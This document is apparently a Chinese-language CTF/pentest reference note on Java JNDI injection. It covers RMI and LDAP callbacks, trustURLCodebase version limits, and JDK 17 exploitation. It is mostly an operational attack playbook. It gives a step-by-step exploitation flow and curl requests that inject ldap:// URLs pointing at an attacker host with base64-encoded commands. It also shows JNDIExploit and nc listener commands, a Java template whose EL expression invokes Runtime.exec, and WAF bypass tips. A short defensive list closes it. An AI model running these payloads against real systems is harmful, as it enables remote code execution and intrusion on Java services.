---
title: JNDI 注入深入：RMI/LDAP 回连、局部工厂与高版本 JDK 利用
categories: ["web"]
topics: ["JNDI", "RMI", "LDAP", "反序列化", "JDK17"]
signals: ["InitialContext.lookup", "ldap://", "rmi://", "Reference", "trustURLCodebase"]
load_when: 看到 JNDI lookup、Log4j/Fastjson 报错，或需要判断 RMI/LDAP 回连与高版本 JDK 利用时
---

# JNDI 注入深入：RMI/LDAP 回连、局部工厂与高版本 JDK 利用

> **适用版本**：JDK 6u141/7u131/8u121 前后、JDK 11/17/21；Tomcat 7–10、Spring Boot 2.x/3.x
> **最后更新**：2026-12-06
> **覆盖**：RMI/LDAP 回连差异、Reference/RemoteReference、BeanFactory+ELProcessor、LDAP javaSerializedData、trustURLCodebase 版本矩阵、JDK 17 与不出网路径
> **参考**：Black Hat 2016《A Journey From JNDI/LDAP Manipulation to RCE》、Oracle JNDI 文档、JNDIExploit

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

JNDI 注入的第一信号不是“看到 lookup”，而是“lookup 的参数能否被外部控制”。先确认可控性，再谈协议与版本；否则很容易把普通配置读取误判成漏洞。

本文用 `[已验证]` 表示在公开环境/本地复现过，`[需实测]` 表示依赖目标 classpath 或补丁级别，`[仅推测]` 表示只有代码路径依据、尚无完整 PoC。

### 第一信号

- 源码或反编译中出现 `InitialContext.lookup(...)`、`ctx.lookup(...)`，且参数来自请求、Header、日志或配置。
- 报错栈出现 `javax.naming`, `com.sun.jndi.rmi`, `com.sun.jndi.ldap`, `NamingManager.getObjectInstance`。
- 日志组件出现 `${jndi:...}`、`${lower:j}ndi` 等混淆，或 Fastjson/Jackson 报 `autoType` 相关异常。
- 请求参数形如 `rmi://`、`ldap://`、`ldaps://`、`iiop://`，或 base64 解码后出现这些前缀。
- 目标能触发 DNS/HTTP 回连，但 HTTP 路径没有预期文件请求，说明可能只完成了 JNDI 握手。

### 5 分钟命令清单

```bash
java -version 2>&1
unzip -p target.jar META-INF/MANIFEST.MF | sed -n '1,40p'
grep -RIn --include='*.java' -E 'InitialContext|lookup\(' . | head -50
grep -RIn --include='*.xml' -E 'jndi|JNDI|ldap://|rmi://' . | head -30
env | grep -Ei 'java|jndi|ldap|trustURL' || true
(command -v ldapsearch && ldapsearch -H ldap://127.0.0.1:389 -x -s base -b '' namingContexts) || true
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `CommunicationException: Connection refused` | 目标尝试回连但端口不可达，先查 listener 与出网策略 |
| `NameNotFoundException` | DN/绑定名错误，或服务端没有返回目标条目 |
| `ClassNotFoundException: Exploit` | 远程 codebase 未加载，通常是 `trustURLCodebase=false` |
| 栈中出现 `Reference` / `NamingManager` | 已进入工厂实例化阶段，重点看 `factoryClassLocation` |
| 只有 DNS 日志、没有 LDAP 查询 | 可能只解析了主机名，或协议在 TLS/端口层失败 |
| `ELException` / `PropertyNotFoundException` | BeanFactory+ELProcessor 链的属性名或表达式有误 |
| `InvalidClassException` / `ClassCastException` | `javaSerializedData` 的 gadget 与目标依赖/版本不匹配 |
| 完全无回连 | 参数未进入 lookup、被 WAF 拦截，或使用了本地协议 |

> 结论：先证明“可控 lookup + 目标出网/本地工厂”，再选择 RMI、LDAP 或纯本地链；不要一上来就发 ysoserial。

## 核心知识点

### 1. 从 lookup 到 ObjectFactory

`InitialContext.lookup(name)` 先按 URL scheme 选择 `InitialContextFactory`，再由 provider 解码远端绑定对象。真正危险的是解码阶段：`Reference` 的工厂类、LDAP 的序列化属性、RMI 的远程 codebase 都可能触发类加载或反序列化。

- `Context.lookup` 只是入口，`NamingManager.getObjectInstance` 才是实例化点。
- `Reference.getFactoryClassName()` 非空时，先尝试本地类加载器；`factoryClassLocation` 只影响是否远程拉取工厂。
- 目标工厂类需实现 `javax.naming.spi.ObjectFactory`，或提供可被 JNDI 调用的 `getObjectInstance` 静态方法。
- `Reference` 的属性通过 `RefAddr` 传递，常见类型是 `StringRefAddr`；值可以是任意字符串，包括 EL 表达式。

### 2. RMI 回连：ReferenceWrapper 与 codebase

RMI 注册表通常返回 `com.sun.jndi.rmi.registry.ReferenceWrapper`，其中包含 `Reference` 与 `ReferenceAddr`。客户端反序列化 wrapper 后调用 `NamingManager.getObjectInstance`；若 `javaCodebase` 指向 HTTP，则按 `trustURLCodebase` 决定是否拉取远程工厂。

- RMI 的远程工厂属性是 `javaCodebase` + `javaFactory`，不是 LDAP 的 `javaSerializedData`。
- JDK 8u121、7u131、6u141 起 `com.sun.jndi.rmi.object.trustURLCodebase=false`；更早版本才允许远程 codebase。
- RMI 回连通常只需目标能访问 `attacker:1099`；绑定名可带路径，如 `rmi://host:1099/Exploit`。
- 若目标只允许 DNS，RMI 握手也会先解析主机名，可用于盲验证，但不能据此判断代码执行成功。
- `rmi://` 的 registry 与对象导出端口可能不同，CTF 中常见 1099 注册、随机端口通信，防火墙需放行。

### 3. LDAP 回连：Reference 与 RemoteReference

LDAP 的 `javaNamingReference` 属性返回 `Reference`；`javaRemoteLocation` 返回 `RemoteReference`，其 `ReferenceAddr` 指向另一台 LDAP，客户端会二次连接。

- `Reference` 常用属性：`javaClassName`、`javaFactory`、`javaCodebase`、`javaReferenceAddress`。
- `RemoteReference` 用于“引用另一台 LDAP 服务器”，不是 RMI 专属；可把真实载荷藏在第二跳，绕过只检查第一跳 IP 的规则。
- LDAP 属性名大小写不敏感，属性值大小写敏感；DN 必须存在，否则客户端拿不到条目。
- `ldap://host:389/Exploit` 的 DN 可以是任意条目；服务端需返回 `javaNamingReference` 或 `javaSerializedData`。
- `ldaps://` 只改变传输层，JNDI 解码逻辑不变；自签证书需目标信任，CTF 中常因握手失败而误判。

### 4. 本地工厂：BeanFactory + ELProcessor

Tomcat 的 `org.apache.naming.factory.BeanFactory` 是“无远程 codebase”场景最常用的利用点。它通过 `forceString` 把属性名映射到 setter 方法，再对 `Reference` 中的字符串值调用该方法。

- 典型 Reference：`factoryClassName=org.apache.naming.factory.BeanFactory`，`forceString=x=eval`，`x` 为 EL 表达式。
- Bean 类选 `javax.el.ELProcessor`，其 `eval(String)` 返回 Object；`BeanFactory` 不要求 setter 返回 void，只看参数类型。
- EL 表达式可通过反射调用 `Runtime`，不依赖 Nashorn；JDK 17 下仍可能成立。
- 前提：目标 classpath 有 Tomcat naming 与 EL API；Spring Boot 内嵌 Tomcat 通常同时具备。
- Tomcat 9/10 对 `forceString` 与 `BeanFactory` 的实现有差异，`[需实测]`；JDK 17 模块化不影响对 public 方法的反射调用。
- 其他本地工厂：Groovy `MethodClosure`、XBean `ClassLoader`、Spring `ClassPathXmlApplicationContext` 配合 setter/refresh，均依赖目标依赖。

### 5. LDAP 返回 javaSerializedData

`javaSerializedData` 是 LDAP 属性中的原始 Java 序列化字节。LDAP provider 在 `Obj.decodeObject` 中先尝试反序列化，再处理 Reference；这条路径不检查 `trustURLCodebase`，但要求目标 classpath 上已有可利用 gadget。

- 常见 gadget：CommonsCollections、CommonsBeanutils、Spring、Groovy、Jdk7u21；JDK 17 下需选无模块冲突且目标依赖存在的链。
- 与 `javaNamingReference` 的区别：前者是“反序列化已有对象”，后者是“按 Reference 实例化工厂”。
- 序列化数据必须是完整 stream（含 magic `AC ED 00 05`），不能只放 payload 片段。
- 用 `ldapsearch -x -H ldap://... -b ...` 观察属性名与 base64 值；注意二进制属性可能被工具转义。
- 目标若配置 `jdk.serialFilter` 或 JDK 21 的默认过滤，`[需实测]` 是否仍能反序列化；失败时转向本地工厂。

### 6. JDK 版本矩阵与 JDK 17

| JDK | RMI 远程 codebase | LDAP 远程 codebase | LDAP 序列化数据 | 备注 |
| --- | --- | --- | --- | --- |
| 6u141 / 7u131 / 8u121 之前 | 允许 | 允许 | 允许 | 最早期的远程工厂利用窗口 |
| 8u121–8u190 | 默认禁止 | 允许 | 允许 | RMI 需显式打开 trustURLCodebase |
| 8u191 / 7u201 / 6u211 之后 | 默认禁止 | 默认禁止 | 允许 | LDAP 远程工厂被关闭，序列化仍在 |
| JDK 11 | 默认禁止 | 默认禁止 | 允许 | 依赖本地 gadget 或工厂 |
| JDK 17 | 默认禁止 | 默认禁止 | 允许 | Nashorn 移除，EL/反射仍可用；强封装影响部分链 |
| JDK 21 | 默认禁止 | 默认禁止 | 受过滤影响 | 动态 agent/序列化限制更严，优先本地工厂 |

- JDK 8u191 之后，`com.sun.jndi.ldap.object.trustURLCodebase=false` 是默认值；用 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true` 可复现旧行为，但生产目标通常不会带。
- JDK 17 仍处理 `javaSerializedData` 与本地 `BeanFactory`，但 `ScriptEngineManager` 默认没有 JavaScript 引擎。
- JDK 17 强封装使部分依赖 `sun.*` 私有字段的链失败；优先选不依赖 `--add-opens` 的链。
- “不出网”时，远程 codebase 与回连型序列化都不可用；只能依赖目标本地工厂 + 请求中可控的 Reference，或本机可达的 LDAP 服务。
- 判断版本不要只看 `java -version`，还要看容器镜像、`JAVA_TOOL_OPTIONS` 与启动脚本中的 `--add-opens`。

## 攻击链与解题流程

### Step 1：确认 lookup 参数可控

**目的**：证明外部输入能进入 JNDI 名称，而不是固定配置。

**命令**：
```bash
grep -RIn --include='*.java' -E '(InitialContext|Context).*lookup|lookup\(' . | head -50
curl -s -H 'X-Api-Version: ldap://127.0.0.1:1389/a' http://target/api | head
```

**前提**：能拿到源码、反编译产物或错误回显。

**失败分支**：参数被白名单校验、被 `URLEncoder` 改变 scheme、或 lookup 在异步线程中无日志；改用 DNS/HTTP 监听器做盲测。

### Step 2：指纹 JDK、容器与依赖

**目的**：决定走远程 codebase、`javaSerializedData` 还是本地工厂。

**命令**：
```bash
java -version 2>&1
unzip -l target.jar | grep -Ei 'tomcat|el-api|groovy|xbean|commons-collections|snakeyaml' | head -30
unzip -p target.jar META-INF/MANIFEST.MF | grep -Ei 'jdk|build|version'
```

**前提**：有 jar/war 或至少错误栈。

**失败分支**：无法读取 jar 时，用 DNS 回连确认出网，再以 `BeanFactory` 或常见 gadget 逐个试探；不要盲发全部链，避免日志告警。

### Step 3：选择协议与回连方式

**目的**：在 RMI、LDAP、LDAPS、本地工厂之间做成本最低的选择。

**命令**：
```bash
# 目标可出网时，先起一个只记录握手的 LDAP/RMI 服务
nc -lvnp 1389
# 目标不出网时，检查本机/内网是否有可达 LDAP
ldapsearch -H ldap://127.0.0.1:389 -x -s base -b '' namingContexts
```

**前提**：知道目标到 attacker 的网络路径，或目标本地有可利用工厂。

**失败分支**：LDAP 握手成功但无后续 HTTP 请求，通常是 `trustURLCodebase=false`；改用 `javaSerializedData` 或本地工厂。

### Step 4：构造并投递载荷

**目的**：让目标在解码阶段触发工厂实例化或反序列化。

**命令**：
```bash
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i 10.0.0.1 -p 8888
# 另一个终端监听 HTTP，确认远程 class 是否被拉取
python3 -m http.server 8888
```

**前提**：载荷中的 IP/端口从目标视角可达；LDAP DN 与绑定名一致。

**失败分支**：`ClassNotFoundException` 说明远程工厂未加载；`InvalidClassException` 说明序列化链不匹配；`ELException` 说明 EL 语法或类缺失。

### Step 5：验证执行与清理

**目的**：把“有回连”与“有代码执行”区分开，并避免污染目标。

**命令**：
```bash
# 用无害命令验证，例如写入唯一文件或 sleep
curl -s 'http://target/api?url=ldap://10.0.0.1:1389/Basic/Command/Base64/c2xlZXAgMw=='
# 检查 HTTP/LDAP 日志中的唯一标识
tail -n 50 jndi-exploit.log
```

**前提**：获得授权；CTF 中确认 flag 位置后再读取。

**失败分支**：只有 DNS 日志而无命令结果，可能被沙箱限制；换用 `BeanFactory` 写文件/读环境变量，或检查目标是否禁用了 `Runtime.exec`。

## 常见变体与绕过

| 变体 | 关键点 | 适用条件 |
| --- | --- | --- |
| RMI `ReferenceWrapper` | `javaCodebase` + `javaFactory` | JDK 低于 8u121，或显式开启 trustURLCodebase |
| LDAP `javaNamingReference` | `javaClassName` + `javaFactory` + `javaCodebase` | JDK 低于 8u191，或本地工厂 |
| LDAP `javaSerializedData` | 直接反序列化，不检查 codebase | 目标 classpath 有可用 gadget |
| `RemoteReference` | 二次跳转到另一台 LDAP | 第一跳被允许、第二跳可达 |
| BeanFactory + ELProcessor | 无远程类加载，纯本地反射 | Tomcat/Spring Boot 带 naming 与 EL |
| Groovy `MethodClosure` | 通过 `forceString` 调 `call` | 目标有 Groovy 且允许方法调用 |
| Spring `ClassPathXmlApplicationContext` | 无参构造 + `setConfigLocation` + `refresh` | 目标有 spring-context，且能写/托管 XML |
| `iiop://` / `corba` | 走 CORBA Naming，旧 JDK 常见 | 目标开放 IIOP，CTF 较少 |
| Log4j2 `${jndi:ldap://...}` | 消息 lookup 触发 | Log4j2 版本低于 2.17，或 lookup 未关闭 |

- 绕过 `trustURLCodebase=false` 的核心不是“再找一个远程地址”，而是改走不检查该属性的路径：`javaSerializedData`、本地工厂、或目标已有类的 setter 链。
- 绕过黑名单时优先找“中间类”而不是直接命中 `Runtime`：`ELProcessor`、`EventHandler`、`MethodClosure` 都可能被单独封禁，需按目标版本换链。
- 只允许 DNS 出网时，JNDI 可用于确认漏洞与版本，但通常无法完成远程类加载；不要把它当成 RCE 证据。
- 目标禁止出网但存在内网 LDAP/AD 时，可尝试 `ldap://内网IP/...`，但响应内容不可控，成功率取决于内网服务是否可写。
- WAF 只拦 `ldap://` 字面量时，可尝试大小写、URL 编码、`${lower:...}`（仅日志场景）或把 scheme 藏在配置值中；不要依赖单一编码。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| JNDIExploit | 一键起 LDAP/HTTP，内置 Tomcat/EL 链 | 需 JDK 8 编译，路径常为 `/Basic/Command/Base64/...` |
| rogue-jndi | 可定制的 LDAP/RMI 服务 | 适合改 `javaSerializedData` 与 Reference |
| ysoserial | 生成 Java 反序列化 gadget | 需与目标依赖匹配，JDK 17 链较少 |
| marshalsec | 起 RMI/LDAP 参考服务 | 适合复现 `ReferenceWrapper` |
| ldapsearch | 验证 LDAP 条目与属性 | OpenLDAP client，注意 base64 输出 |
| JDK 8u191 / 8u121 | 复现版本差异 | 用容器保留多个版本 |
| Python `http.server` | 托管远程 factory class | 仅用于授权测试 |

### 模板 1：BeanFactory + ELProcessor 的 Reference

```java
import javax.naming.Reference;
import javax.naming.StringRefAddr;

public class MakeRef {
    public static void main(String[] args) throws Exception {
        Reference ref = new Reference(
            "javax.el.ELProcessor",
            "org.apache.naming.factory.BeanFactory",
            null
        );
        ref.add(new StringRefAddr("forceString", "x=eval"));
        ref.add(new StringRefAddr("x",
            "''.getClass().forName('java.lang.Runtime')"
          + ".getMethod('getRuntime',null).invoke(null,null).exec('id')"));
        // 将 ref 交给 LDAP/RMI 服务返回；不要直接序列化后发给不可信目标
        System.out.println(ref);
    }
}
```

该表达式依赖 EL 对反射调用的支持，`[需实测]`；JDK 17 若报 `ELException`，先把表达式缩短为 `1+1` 验证 `forceString` 是否生效，再逐步加反射。

### 模板 2：JNDIExploit 快速验证

```bash
# 1. 启动服务，记录 LDAP 与 HTTP 日志
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i 10.0.0.1 -p 8888

# 2. 先验证握手，不执行命令
curl -s 'http://target/api?url=ldap://10.0.0.1:1389/Basic/TomcatEcho'

# 3. 再执行无害命令（sleep），确认不是只回连
curl -s 'http://target/api?url=ldap://10.0.0.1:1389/Basic/Command/Base64/c2xlZXAgMw=='

# 4. 观察 HTTP 是否真的拉取了 Exploit.class
tail -n 80 jndi-exploit.log
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 DNS 回连当成 RCE | 只有 A 记录查询，没有 LDAP bind 或 HTTP GET | 同时抓 53/1389/8000 端口，确认协议阶段 |
| RMI/LDAP 端口混用 | `Connection refused` 或一直挂起 | `nc -vz host 1099`、`nc -vz host 1389` 分别测 |
| 忽略 `trustURLCodebase` | `ClassNotFoundException`，HTTP 无请求 | 查 JDK 版本与 `-D` 参数，改用本地工厂 |
| EL 表达式写错 | `ELException`、`PropertyNotFoundException` | 先用 `1+1` 验证 `eval` 被调用，再换 payload |
| gadget 与依赖不匹配 | `InvalidClassException`、`NoClassDefFoundError` | 用 `unzip -l` 确认目标 jar，选对应 ysoserial 链 |
| LDAP DN 不存在 | `NameNotFoundException` | `ldapsearch -s base -b ''` 查 namingContexts，再查目标 DN |
| 序列化数据缺 magic | `StreamCorruptedException` | `xxd` 检查前 4 字节是否为 `aced 0005` |
| 高版本 JDK 强封装 | `InaccessibleObjectException` | 换不依赖私有字段的链，或确认启动参数有 `--add-opens` |

## 进阶方向

- 研究 `com.sun.jndi.ldap.object.trustSerialData` 与 `jdk.serialFilter` 在 JDK 17/21 的实际默认值，`[需实测]`，不要只按旧文章判断。
- 关注本地工厂的“组合拳”：`BeanFactory` 实例化 `ELProcessor`、`Groovy`、`XBean`，再通过 setter 触发二次加载。
- 把 JNDI 与其他入口串联：Log4j2 lookup、Fastjson `autoType`、SnakeYAML `!!`、JDBC URL 的 `autoDeserialize`。
- 在无出网环境中，研究目标本机已存在的 LDAP 服务、`ldap://127.0.0.1` 与容器内 DNS，但不要假设一定能 RCE。
- 防御视角：关闭不必要的 JNDI lookup、升级 JDK、设置 `trustURLCodebase=false`、限制 `Runtime.exec` 与出网，并审计 `InitialContext` 的使用。

## 参考来源

1. A Journey From JNDI/LDAP Manipulation to Remote Code Execution Dream Land — https://www.blackhat.com/docs/us-16/materials/us-16-Lee-A-Journey-From-JNDI-LDAP-Manipulation-To-RCE.pdf（访问于 2026-12-06）
2. Oracle JNDI Overview — https://docs.oracle.com/javase/jndi/tutorial/（访问于 2026-12-06）
3. Oracle LDAP Provider Reference — https://docs.oracle.com/javase/8/docs/technotes/guides/jndi/jndi-ldap.html（访问于 2026-12-06）
4. JNDIExploit — https://github.com/feihong-cs/JNDIExploit（访问于 2026-12-06）
5. JNDI-Injection-Exploit — https://github.com/welk1n/JNDI-Injection-Exploit（访问于 2026-12-06）
6. rogue-jndi — https://github.com/veracode/rogue-jndi（访问于 2026-12-06）
7. marshalsec — https://github.com/mbechler/marshalsec（访问于 2026-12-06）
8. Veracode: Exploiting JNDI Injections in Java — https://www.veracode.com/blog/research/exploiting-jndi-injections-java（访问于 2026-12-06）
9. CVE-2021-44228 官方说明 — https://logging.apache.org/log4j/2.x/security.html（访问于 2026-12-06）
